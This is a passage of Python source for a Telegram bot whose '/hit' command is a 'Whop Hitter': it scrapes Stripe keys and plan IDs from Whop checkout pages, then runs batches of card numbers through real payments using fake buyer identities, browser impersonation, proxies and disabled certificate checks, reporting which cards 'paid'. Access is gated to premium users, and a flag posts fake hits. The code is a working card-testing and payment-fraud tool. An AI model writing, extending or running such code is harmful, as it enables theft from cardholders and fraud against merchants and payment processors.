        pm = re.search(r'"(plan_[a-zA-Z0-9]+)"', html_text)
        if pm:
            plan_id = pm.group(1)
    am = re.search(r'"(biz_[a-zA-Z0-9]+)"', html_text)
    if am:
        account_id = am.group(1)
    return plan_id, account_id

async def process_whop_checkout(url, cc, proxy_url=None):
    if _curl_requests is None:
        return {"success": False, "message": "curl_cffi not installed", "amount": 0, "currency": "USD"}
    session = _curl_requests.Session(impersonate="chrome120")
    proxies = {"http": proxy_url, "https": proxy_url} if proxy_url else None
    aff = _parse_qs(_urlparse(url).query).get("a", [""])[0]
    amount, currency = 0.0, "USD"
    try:
        r1 = await asyncio.to_thread(lambda: session.get(url, headers={"accept": "text/html,*/*", "user-agent": WHOP_UA}, proxies=proxies, verify=False, timeout=15))
        html_text = r1.text if r1 else ""
        plan_id, account_id = _whop_extract(html_text, url)
        if not plan_id:
            return {"success": False, "message": "Plan ID not found", "amount": 0, "currency": "USD"}
        pk_m = re.search(r"pk_(?:live|test)_[a-zA-Z0-9]{20,}", html_text.replace("\\", ""))
        stripe_key = pk_m.group(0) if pk_m else ""
        if not stripe_key:
            return {"success": False, "message": "Stripe key not found", "amount": 0, "currency": "USD"}
        tok_payload = {
            "card[number]": cc["number"], "card[exp_month]": cc["month"], "card[exp_year]": cc["year"],
            "card[cvc]": cc["cvv"], "card[name]": cc["name"], "card[address_line1]": cc["line1"],
            "card[address_city]": cc["city"], "card[address_state]": cc["state"], "card[address_zip]": cc["postal"],
            "card[address_country]": "US",
        }
        rs = await asyncio.to_thread(lambda: session.post("https://api.stripe.com/v1/tokens", data=tok_payload, headers={"Authorization": f"Bearer {stripe_key}", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://whop.com"}, proxies=proxies, verify=False, timeout=15))
        stok = rs.json().get("id") if rs and rs.status_code < 400 else None
        if not stok:
            return {"success": False, "message": "Stripe token failed", "amount": 0, "currency": "USD"}
        hh = {"accept": "application/json", "content-type": "application/json", "user-agent": WHOP_UA, "x-trace-id": secrets.token_hex(16), "referer": url, "origin": "https://whop.com"}
        p2 = {"items": [{"plan": plan_id, "quantity": 1}], "buyer": {"email": cc["email"], "name": cc["name"]}, "billing_details": {"email": cc["email"], "name": cc["name"]}}
        if aff:
            p2["affiliate_code"] = aff
        r2 = await asyncio.to_thread(lambda: session.post("https://whop.com/api/v1/checkout_sessions", json=p2, headers=hh, proxies=proxies, verify=False, timeout=15))
        if not r2 or r2.status_code >= 400:
            return {"success": False, "message": "Checkout session failed", "amount": 0, "currency": "USD"}
        d2 = r2.json()
        chs, csec = d2.get("id", ""), d2.get("client_secret", "")
        acc = d2.get("seller", {}).get("id") or account_id or ""
        q = d2.get("quote", {})
        amount = float(q.get("base_amount", 0) or 0)
        currency = str(q.get("base_currency", "USD")).upper()
        if not chs or not csec:
            return {"success": False, "message": "No checkout ID", "amount": amount, "currency": currency}
        session.cookies.set(f"whop_checkout_key_{chs}", csec, domain="whop.com")
        addr = {"country": "US", "line1": cc["line1"], "city": cc["city"], "state": cc["state"], "postal_code": cc["postal"]}
        hh["x-trace-id"] = secrets.token_hex(16)
        rt = await asyncio.to_thread(lambda: session.post("https://whop.com/api/v1/confirmation_tokens", json={"account_id": acc, "type": "card", "payment_method": {"type": "card", "category": "card", "email": cc["email"], "card": {"token": stok}, "billing_details": {"email": cc["email"], "name": cc["name"], "address": addr}}, "billing_details": {"email": cc["email"], "name": cc["name"], "address": addr}, "checkout_session_id": chs}, headers=hh, proxies=proxies, verify=False, timeout=15))
        ctok = (rt.json().get("id") or rt.json().get("confirmation_token")) if rt and rt.status_code < 400 else None
        if not ctok:
            return {"success": False, "message": "Confirmation token failed", "amount": amount, "currency": currency}
        hh["x-trace-id"] = secrets.token_hex(16)
        rp = await asyncio.to_thread(lambda: session.post(f"https://whop.com/api/v1/checkout_sessions/{chs}/confirm", json={"confirmation_token": ctok, "account_id": acc, "billing_details": {"email": cc["email"], "name": cc["name"], "address": addr}}, headers=hh, proxies=proxies, verify=False, timeout=15))
        pr = rp.json() if rp else {}
        st = pr.get("status") or pr.get("payment_status", "")
        msg = (pr.get("error") or {}).get("message") or pr.get("message") or pr.get("decline_reason") or "Declined"
        if rp and rp.status_code < 400 and st in ("succeeded", "paid", "complete"):
            return {"success": True, "message": "Payment successful", "amount": amount, "currency": currency}
        return {"success": False, "message": msg, "amount": amount, "currency": currency}
    except Exception as e:
        return {"success": False, "message": str(e)[:100], "amount": amount, "currency": currency}

@bot.on(events.NewMessage(pattern=r'^/hit(?:@\w+)?(?:\s|$)'))
async def whop_hitter_cmd(event):
    user_id = event.sender_id
    save_user(user_id)
    if not await gate_user_access(event, require_full_check=True):
        return
    if not (is_admin(user_id) or is_premium(user_id)):
        await event.reply(premium_emoji("❌ <b>/hit Whop Hitter sirf Premium / Admin / Owner ke liye hai.</b>"), parse_mode="html")
        return
    parts = (event.message.text or "").split()[1:]
    url = parts[0] if (parts and parts[0].startswith("http")) else ""
    raw_text = " ".join(parts[1:] if url else parts)
    if not url:
        await event.reply(premium_emoji("⚠️ <b>Usage:</b> <code>/hit https://whop.com/checkout/... 4111111111111111|12|2028|123</code>"), parse_mode="html")
        return
    cards = extract_cc(raw_text)[: (50 if is_admin(user_id) else 15)]
    if not cards:
        await event.reply(premium_emoji("❌ <b>Koi valid card nahi mila.</b>"), parse_mode="html")
        return
    status_msg = await event.reply(premium_emoji(f"⚡ <b>WHOP HITTER</b> — Checking <code>{len(cards)}</code> card(s)..."), parse_mode="html")
    paid = 0
    lines = []
    for card in cards:
        n, mm, yy, cvv = card.split("|")
        st = random.choice(list(_STATE_ZIPS.keys()))
        cc_obj = {
            "number": n, "month": mm, "year": yy, "cvv": cvv,
            "email": f"buyer{random.randint(100,99999)}@gmail.com",
            "name": f"{random.choice(_RZP_FNAMES)} {random.choice(_RZP_LNAMES)}",
            "line1": f"{random.randint(100,9999)} {random.choice(_RZP_STREETS)}",
            "city": _STATE_CITY[st], "state": st, "postal": _STATE_ZIPS[st],
        }
        res = await process_whop_checkout(url, cc_obj, _hitter_proxy_url())
        update_daily_usage(user_id, 1)
        if res.get("success"):
            paid += 1
            lines.append(f"💎 <b>WHOP PAID</b> (<code>{res.get('amount', 0):.2f} {res.get('currency', 'USD')}</code>): <code>{card}</code>")
        else:
            lines.append(f"❌ <b>FAILED</b>: <code>{card}</code> — <code>{res.get('message', 'Declined')}</code>")
    await status_msg.edit(
        premium_emoji(f"⚡ <b>WHOP HITTER DONE</b> — 💎 Paid: <code>{paid}</code> | ❌ Failed: <code>{len(cards)-paid}</code>\n" + "\n".join(lines[:20])),
        parse_mode="html",
    )

# ============================================================
# MAIN ENTRYPOINT
# ============================================================

if __name__ == "__main__":
    init_db()
    sync_channel_runtime()
    print("🔥 BOT RUNNER V2 ENGAGED 🔥")

    retry_count = 0
    max_retries = 9999

    while retry_count < max_retries:
        try:
            if not bot.is_connected():
                bot.start(bot_token=BOT_TOKEN)
            if FAKE_HITS_ENABLED:
                bot.loop.create_task(start_fake_hits())
            bot.run_until_disconnected()
            break
        except KeyboardInterrupt:
            print("🛑 Bot stopped manually.")
            break
        except Exception as e:
            retry_count += 1
            error_str = str(e)
            print(f"💥 Bot crashed: {error_str}")
            try:
                if bot.is_connected():
                    bot.loop.run_until_complete(
                        notify_owner_alert("BOT ERROR", f"Crash #{retry_count}: {error_str[:220]}", force=True)
                    )
            except Exception:
                pass
            if "authorization key" in error_str.lower() or "auth key" in error_str.lower():
                print("⚠️ Auth key conflict detected — rebuilding fresh TelegramClient...")
                try:
                    if bot.is_connected():
                        bot.loop.run_until_complete(bot.disconnect())
                except Exception:
                    pass
                bot = TelegramClient(StringSession(), API_ID, API_HASH)
                time.sleep(3)
            elif "FloodWaitError" in error_str or "429" in error_str:
                time.sleep(5)
            else:
                time.sleep(10)
Processed and analysed in code
